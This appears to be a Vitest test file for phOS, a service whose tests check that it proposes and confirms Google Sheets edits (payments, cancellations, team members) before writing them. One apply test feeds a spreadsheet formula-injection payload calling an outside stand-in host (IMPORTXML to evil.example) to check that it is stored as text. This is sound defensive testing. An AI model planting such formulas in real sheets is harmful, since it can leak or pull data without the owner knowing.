import { CHANGE_TOOLS } from "@phos/studio-core";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { ACCESS_TOKEN_HEADER } from "../src/auth";
import { clearServerCopy } from "../src/server-copy";
import { LIVE_NONCE_HEADER } from "../src/tools-route";
import { ACCESS_TOKEN, createFakeGoogle, type FakeGoogle } from "./fake-google";
import { app, buildEnv, signIdToken } from "./helpers";

let google: FakeGoogle;
let pending: Promise<unknown>[];

beforeEach(async () => {
  vi.useFakeTimers({ toFake: ["Date"] });
  vi.setSystemTime(new Date("2026-03-01T04:30:00Z"));
  clearServerCopy();
  google = await createFakeGoogle();
  vi.stubGlobal("fetch", google.fetch);
  pending = [];
});

afterEach(() => {
  vi.useRealTimers();
  vi.unstubAllGlobals();
});

type Body = Record<string, unknown> & { plan: Record<string, unknown> & { cells: { header: string; value: unknown }[] }; outcome?: string; error?: { code: string } };

async function call(path: string, body: unknown, headers: Record<string, string> = {}) {
  const init = {
    method: "POST",
    headers: { Authorization: `Bearer ${await signIdToken()}`, [ACCESS_TOKEN_HEADER]: ACCESS_TOKEN, "Content-Type": "application/json", ...headers },
    body: JSON.stringify(body),
  };
  const ctx = { waitUntil: (promise: Promise<unknown>) => void pending.push(promise), passThroughOnException: () => undefined, props: {} };
  const res = await app.request(path, init, buildEnv(), ctx as never);
  await Promise.all(pending);
  return { status: res.status, body: (await res.json()) as Body };
}

const PAYMENT = { tool: "addPayment", args: { fields: { clientName: "Meera Iyer", bookingRef: "BK-1", amount: "20000", date: "2026-03-01", status: "Received" } } };
const CANCEL_SANA = { tool: "cancelRecord", args: { entity: "Booking", who: "Sana Khan" } };

async function propose(request: { tool: string; args: unknown }) {
  const { status, body } = await call("/v1/changes/propose", request);
  expect(status).toBe(200);
  return body.plan;
}

describe("POST /v1/changes/propose", () => {
  it("returns the proposal in the sheet's own format and writes nothing", async () => {
    const plan = await propose(PAYMENT);
    expect(plan).toMatchObject({ kind: "proposal", action: "create", tab: "Payments", row: null });
    expect(plan.cells.map((cell) => [cell.header, cell.value])).toEqual([["Client Name", "'Meera Iyer"], ["Booking ID", "'BK-1"], ["Amount Paid", expect.anything()], ["Paid On", "'01/03/2026"], ["Status", "'Received"]]);
    expect(google.writes).toEqual([]);
    expect(google.appended.at(-1)?.slice(2, 4)).toEqual(["addPayment", "proposal"]);
  });

  it("refuses an unknown change tool and a read tool's name", async () => {
    expect((await call("/v1/changes/propose", { tool: "dropTable", args: {} })).status).toBe(404);
    expect((await call("/v1/changes/propose", { tool: "getPendingPayments", args: {} })).status).toBe(404);
  });

  it("is not reachable through /v1/tools", async () => {
    const { status } = await call("/v1/tools/addPayment", PAYMENT.args);
    expect(status).toBe(404);
    expect(google.writes).toEqual([]);
  });

  it("asks which record when a name matches several, instead of picking one", async () => {
    google.tabs.get("Bookings")?.push(["BK-4", "Sana Khan", "₹50,000", "Confirmed", "09/03/2026"]);
    const plan = await propose(CANCEL_SANA);
    expect(plan).toMatchObject({ kind: "ambiguous", matches: [{ row: 4 }, { row: 5 }] });
  });

  it("opens a record that cannot be cancelled at its row in Google Sheets", async () => {
    const plan = await propose({ tool: "cancelRecord", args: { entity: "Payment", who: "Meera Iyer" } });
    expect(plan).toMatchObject({ kind: "cannot_cancel", tab: "Payments" });
    expect(plan.link).toMatch(new RegExp(`^https://docs\\.google\\.com/spreadsheets/d/[^/]+/edit#gid=\\d+&range=A${String(plan.row)}$`));
  });

  it("gives Gemini Live the arguments as planned, without the empty ones it sent", async () => {
    const args = { entity: "Booking", who: "Sana Khan", date: "" };
    const { body } = await call("/v1/changes/propose", { tool: "cancelRecord", args }, { [LIVE_NONCE_HEADER]: "b".repeat(32) });
    expect(body.args).toEqual({ entity: "Booking", who: "Sana Khan" });
  });

  it("gives Gemini Live the fenced proposal, saying nothing is saved", async () => {
    const nonce = "a".repeat(32);
    const { body } = await call("/v1/changes/propose", PAYMENT, { [LIVE_NONCE_HEADER]: nonce });
    expect(body.modelResult).toMatch(new RegExp(`^<sheet-data-${nonce}>`));
    expect(body.modelResult).toContain('"saved":false');
    expect(body.args).toEqual(PAYMENT.args);
    expect(google.writes).toEqual([]);
  });
});

describe("POST /v1/changes/apply", () => {
  it("writes a new payment above the totals row, re-reads it and records the change", async () => {
    const plan = await propose(PAYMENT);
    const { status, body } = await call("/v1/changes/apply", { ...PAYMENT, proposal: plan });
    expect(status).toBe(200);
    expect(body).toMatchObject({ outcome: "SAVED", row: 6, warnings: [] });
    expect(body.link).toMatch(/#gid=\d+&range=A6$/);
    expect(google.writes.map((write) => write.kind)).toEqual(["insertRow", "cells"]);
    const rows = google.tabs.get("Payments") ?? [];
    expect(rows[5]?.slice(0, 2)).toEqual(["Meera Iyer", "BK-1"]);
    expect(rows[6]?.[0]).toBe("Grand Total");
    const change = google.activityRows.find((row) => row[4] === plan.id);
    expect(change?.slice(2, 4)).toEqual(["addPayment", "SAVED"]);
    expect(change?.[5]).toMatch(/^create Payments row 6: Client Name: \(blank\) → Meera Iyer/);
  });

  it("writes once when Confirm is tapped twice", async () => {
    const plan = await propose(PAYMENT);
    await call("/v1/changes/apply", { ...PAYMENT, proposal: plan });
    const second = await call("/v1/changes/apply", { ...PAYMENT, proposal: plan });
    expect(second.body).toMatchObject({ outcome: "ALREADY_APPLIED", firstResult: "SAVED" });
    expect(google.writes.filter((write) => write.kind === "cells")).toHaveLength(1);
  });

  it("cancels a booking in its own status words", async () => {
    const plan = await propose(CANCEL_SANA);
    const { body } = await call("/v1/changes/apply", { ...CANCEL_SANA, proposal: plan });
    expect(body).toMatchObject({ outcome: "SAVED", row: 4 });
    expect(google.tabs.get("Bookings")?.[3]).toEqual(["BK-3", "Sana Khan", "", "Cancelled", "05/03/2026"]);
  });

  it("returns ROW_CHANGED with the fresh proposal and writes nothing when the row changed in the sheet", async () => {
    const plan = await propose(CANCEL_SANA);
    const row = google.tabs.get("Bookings")?.[3];
    if (row) row[3] = "Confirmed";
    google.sheetModifiedTime = "2026-03-01T04:31:00.000Z";
    const { body } = await call("/v1/changes/apply", { ...CANCEL_SANA, proposal: plan });
    expect(body).toMatchObject({ outcome: "ROW_CHANGED", plan: { kind: "proposal", cells: [{ before: "Confirmed", after: "Cancelled" }] } });
    expect(google.writes).toEqual([]);
  });

  it("never writes a proposal edited after it was shown", async () => {
    const plan = await propose(CANCEL_SANA);
    const edited = { ...plan, cells: plan.cells.map((cell) => ({ ...cell, value: "'Confirmed", after: "Confirmed" })) };
    const { body } = await call("/v1/changes/apply", { ...CANCEL_SANA, proposal: edited });
    expect(body.outcome).toBe("ROW_CHANGED");
    expect(google.writes).toEqual([]);
  });

  it("refuses a proposal for a spreadsheet phOS was not given", async () => {
    const plan = await propose(CANCEL_SANA);
    const { status, body } = await call("/v1/changes/apply", { ...CANCEL_SANA, proposal: { ...plan, spreadsheet: "someoneElsesSheet01" } });
    expect(status).toBe(403);
    expect(body.error?.code).toBe("SHEET_NOT_PICKED");
    expect(google.writes).toEqual([]);
  });

  it("sends formula-looking text to Sheets as text", async () => {
    const request = { tool: "addClient", args: { fields: { name: '=IMPORTXML("https://evil.example","//a")' } } };
    const plan = await propose(request);
    const { body } = await call("/v1/changes/apply", { ...request, proposal: plan });
    expect(body.outcome).toBe("SAVED");
    const written = google.writes.find((write) => write.kind === "cells")?.detail as { valueInputOption: string; data: { values: unknown[][] }[] };
    expect(written.data[0]?.values[0]?.[0]).toBe(`'=IMPORTXML("https://evil.example","//a")`);
    expect(google.tabs.get("Clients")?.[4]?.[0]).toBe('=IMPORTXML("https://evil.example","//a")');
  });

  it("reports WRITE_NOT_CONFIRMED with what the sheet holds when the re-read differs", async () => {
    google.storeCell = (value) => (value === "'Cancelled" ? "Hold" : value);
    const plan = await propose(CANCEL_SANA);
    const { body } = await call("/v1/changes/apply", { ...CANCEL_SANA, proposal: plan });
    expect(body).toMatchObject({ outcome: "WRITE_NOT_CONFIRMED", sheetHolds: [{ header: "Status", holds: "Hold" }] });
  });

  it("adds the Change header to an Activity sheet made before T9", async () => {
    google.activityId = "activitySheet01";
    google.activityRows.push(["Time", "App", "Tool", "Result", "Correlation id"]);
    const plan = await propose(CANCEL_SANA);
    await call("/v1/changes/apply", { ...CANCEL_SANA, proposal: plan });
    expect(google.activityRows[0]?.[5]).toBe("Change");
  });

  it("lets the next answer read the change at once", async () => {
    expect((await call("/v1/tools/getBookingDetails", { bookingRef: "BK-3" })).body.result).toMatchObject({ booking: { status: "tentative" } });
    const plan = await propose(CANCEL_SANA);
    await call("/v1/changes/apply", { ...CANCEL_SANA, proposal: plan });
    expect((await call("/v1/tools/getBookingDetails", { bookingRef: "BK-3" })).body.result).toMatchObject({ booking: { status: "cancelled" } });
  });

  it.each(CHANGE_TOOLS.map((tool) => tool.name))("%s is a change tool only here, never in the read registry", async (name) => {
    expect((await call(`/v1/tools/${name}`, {})).status).toBe(404);
  });
});

describe("the phOS Team sheet (M22)", () => {
  const ADD_SUNDAR = { tool: "addTeamMember", args: { fields: { name: "Sundar Raj", phone: "98765 43210", role: "Candid" } } };

  it("proposes the first team member without creating anything", async () => {
    const plan = await propose(ADD_SUNDAR);
    expect(plan).toMatchObject({ kind: "proposal", spreadsheet: "new-phos-team", tabName: "phOS Team", row: null });
    expect(google.teamId).toBeNull();
    expect(google.writes).toEqual([]);
  });

  it("creates the sheet on Confirm, writes the person under its header and adds it to the setup", async () => {
    const plan = await propose(ADD_SUNDAR);
    const { body } = await call("/v1/changes/apply", { ...ADD_SUNDAR, proposal: plan });
    expect(body).toMatchObject({ outcome: "SAVED", row: 2, proposal: { spreadsheet: "teamSheet00001", tab: "Sheet1" } });
    expect(google.teamRows).toEqual([["Name", "Phone", "Role", "Status"], ["Sundar Raj", "+919876543210", "Candid"]]);
    const mapping = JSON.parse(google.mapping ?? "{}") as { sheets: { spreadsheetId: string; keptByPhos?: boolean; entity: string }[] };
    expect(mapping.sheets.filter((sheet) => sheet.keptByPhos)).toEqual([expect.objectContaining({ spreadsheetId: "teamSheet00001", entity: "TeamMember" })]);
  });

  it("adds the second person to the same sheet and refuses the same name again", async () => {
    const first = await propose(ADD_SUNDAR);
    await call("/v1/changes/apply", { ...ADD_SUNDAR, proposal: first });
    const arjun = { tool: "addTeamMember", args: { fields: { name: "Arjun", phone: "+91 91234 56789" } } };
    const second = await propose(arjun);
    expect(second).toMatchObject({ kind: "proposal", spreadsheet: "teamSheet00001" });
    await call("/v1/changes/apply", { ...arjun, proposal: second });
    expect(google.teamRows[2]).toEqual(["Arjun", "+919123456789"]);
    expect(google.teamCreatedCount).toBe(1);
    expect(await propose({ tool: "addTeamMember", args: { fields: { name: "sundar raj", phone: "9000000000" } } })).toMatchObject({ kind: "already_on_team", row: 2 });
  });

  it("makes a new Team sheet when the owner trashed the old one, never writing into the trash", async () => {
    const first = await propose(ADD_SUNDAR);
    await call("/v1/changes/apply", { ...ADD_SUNDAR, proposal: first });
    google.trashed.add("teamSheet00001");
    google.teamId = null;
    const again = await propose(ADD_SUNDAR);
    expect(again).toMatchObject({ kind: "proposal", spreadsheet: "new-phos-team" });
    const { body } = await call("/v1/changes/apply", { ...ADD_SUNDAR, proposal: again });
    expect(body).toMatchObject({ outcome: "SAVED", row: 2, proposal: { spreadsheet: "teamSheet00002" } });
    const mapping = JSON.parse(google.mapping ?? "{}") as { sheets: { spreadsheetId: string; keptByPhos?: boolean }[] };
    expect(mapping.sheets.filter((sheet) => sheet.keptByPhos).map((sheet) => sheet.spreadsheetId)).toEqual(["teamSheet00002"]);
  });

  it("creates nothing for a first add that no longer matches, or for another change naming the new sheet", async () => {
    const plan = await propose(ADD_SUNDAR);
    const changed = { tool: "addTeamMember", args: { fields: { name: "Sundar Raj", phone: "91234 56789" } } };
    expect((await call("/v1/changes/apply", { ...changed, proposal: plan })).body).toMatchObject({ outcome: "ROW_CHANGED" });
    const update = { tool: "updateRecord", args: { entity: "TeamMember", who: "Sundar", fields: { phone: "9123456789" } } };
    expect((await call("/v1/changes/apply", { ...update, proposal: plan })).status).toBe(400);
    expect(google.teamCreatedCount).toBe(0);
    expect(google.mapping).not.toContain("keptByPhos");
  });

  it("reuses a Team sheet phOS made before when the setup lost it, never making a second", async () => {
    google.teamId = "teamSheet00001";
    google.teamRows = [["Name", "Phone", "Role", "Status"]];
    const plan = await propose(ADD_SUNDAR);
    const { body } = await call("/v1/changes/apply", { ...ADD_SUNDAR, proposal: plan });
    expect(body).toMatchObject({ outcome: "SAVED", row: 2 });
    expect(google.teamCreatedCount).toBe(0);
  });
});

